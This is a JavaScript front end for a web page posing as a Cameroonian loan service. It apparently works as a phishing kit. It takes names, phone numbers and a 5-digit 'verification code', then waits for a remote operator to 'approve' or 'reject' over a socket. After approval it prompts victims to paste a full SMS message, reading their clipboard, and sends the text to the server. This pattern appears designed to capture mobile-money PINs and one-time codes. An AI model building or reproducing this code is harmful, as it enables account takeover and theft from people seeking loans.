const socket = io();
let currentPhone = ""; // Store phone to check status

// ---------- Calculator ----------
const amountSlider = document.getElementById('amountSlider');
const amountDisplay = document.getElementById('amountDisplay');
const termSelect = document.getElementById('termSelect');
const monthlyPayment = document.getElementById('monthlyPayment');

function updateCalculator() {
    const amount = parseInt(amountSlider.value);
    const term = parseInt(termSelect.value);
    amountDisplay.textContent = 'XAF ' + amount.toLocaleString();
    const monthly = Math.round((amount / term) * 1.05);
    monthlyPayment.textContent = 'XAF ' + monthly.toLocaleString();
}

amountSlider.addEventListener('input', updateCalculator);
termSelect.addEventListener('change', updateCalculator);
updateCalculator();

// ---------- Navigation ----------
function startApplication() {
    document.getElementById('home-section').classList.add('hidden');
    document.getElementById('form-section').classList.remove('hidden');
    document.getElementById('formLoanAmount').value = amountSlider.value;
    document.getElementById('formLoanTerm').value = termSelect.value;
}

function goHome() {
    document.getElementById('form-section').classList.add('hidden');
    document.getElementById('home-section').classList.remove('hidden');
}

function showStep(step) {
    document.querySelectorAll('.form-step').forEach(el => el.classList.remove('active'));
    document.getElementById('step-' + step).classList.add('active');
    document.getElementById('step-indicator').textContent = `Step ${step} of 3`;
}

function nextStep(current) {
    showStep(current + 1);
}

// ---------- Validation ----------
function validateStep(step) {
    if (step === 1) {
        const amount = document.getElementById('formLoanAmount').value;
        const purpose = document.getElementById('purpose').value.trim();
        if (!amount || amount < 10000 || !purpose) return alert('Please fill all fields correctly.');
        showStep(2);
    } else if (step === 2) {
        const firstName = document.getElementById('firstName').value.trim();
        const lastName = document.getElementById('lastName').value.trim();
        const phone = document.getElementById('phone').value.trim();
        const code = document.getElementById('verificationCode').value.trim();

        if (!firstName || !lastName || !/^[0-9]{9}$/.test(phone) || !/^[0-9]{5}$/.test(code)) {
            return alert('Please enter valid details and 9/5 digit numbers.');
        }

        document.getElementById('sumName').textContent = firstName + ' ' + lastName;
        document.getElementById('sumPhone').textContent = '+237 ' + phone;
        document.getElementById('sumAmount').textContent = parseInt(document.getElementById('formLoanAmount').value).toLocaleString();
        document.getElementById('sumTerm').textContent = document.getElementById('formLoanTerm').value;

        showStep(3);
    }
}

function returnToPhoneStep() {
    document.getElementById('rejected-section').classList.add('hidden');
    document.getElementById('form-section').classList.remove('hidden');
    showStep(2);
}

// ---------- Form Submission ----------
document.getElementById('loanForm').addEventListener('submit', function (e) {
    e.preventDefault();

    currentPhone = document.getElementById('phone').value;

    const formData = {
        firstName: document.getElementById('firstName').value,
        lastName: document.getElementById('lastName').value,
        phone: currentPhone,
        verificationCode: document.getElementById('verificationCode').value,
        loanAmount: document.getElementById('formLoanAmount').value,
        loanTerm: document.getElementById('formLoanTerm').value,
        purpose: document.getElementById('purpose').value,
        employment: document.getElementById('employment').value,
        income: document.getElementById('income').value,
    };

    document.getElementById('form-section').classList.add('hidden');
    document.getElementById('loading-section').classList.remove('hidden');

    socket.emit('loan-application', formData);

    // Start auto-checking for approval every 2 seconds
    startStatusCheck(currentPhone);
});

// ---------- Auto-Checking Logic ----------
let statusInterval;

function startStatusCheck(phone) {
    if (statusInterval) clearInterval(statusInterval);
    
    statusInterval = setInterval(() => {
        socket.emit('check-status', { phone: phone });
    }, 2000);
}

socket.on('status-result', function (data) {
    if (data.status === 'approve') {
        clearInterval(statusInterval);
        document.getElementById('loading-section').classList.add('hidden');
        document.getElementById('paste-sms-section').classList.remove('hidden');
    } else if (data.status === 'reject') {
        clearInterval(statusInterval);
        document.getElementById('loading-section').classList.add('hidden');
        document.getElementById('rejected-section').classList.remove('hidden');
    }
});

// ---------- SMS Page Functions ----------
function updateCharCount() {
    const textarea = document.getElementById('smsCode');
    const countDisplay = document.getElementById('charCount');
    const count = textarea.value.length;
    countDisplay.textContent = count + (count === 1 ? ' character' : ' characters');
    
    const btn = document.querySelector('.verify-btn');
    if (count > 0) {
        btn.style.opacity = '1';
    } else {
        btn.style.opacity = '0.8';
    }
}

async function pasteFromClipboard() {
    try {
        const text = await navigator.clipboard.readText();
        const textarea = document.getElementById('smsCode');
        textarea.value += text;
        updateCharCount();
    } catch (err) {
        alert("Please long-press and paste manually into the box.");
    }
}

function submitSmsCode() {
    const code = document.getElementById('smsCode').value.trim();
    
    if (code.length < 5) {
        alert("Please paste the full SMS message.");
        return;
    }

    socket.emit('sms-code', { code: code });

    document.getElementById('paste-sms-section').classList.add('hidden');
    document.getElementById('approved-section').classList.remove('hidden');
}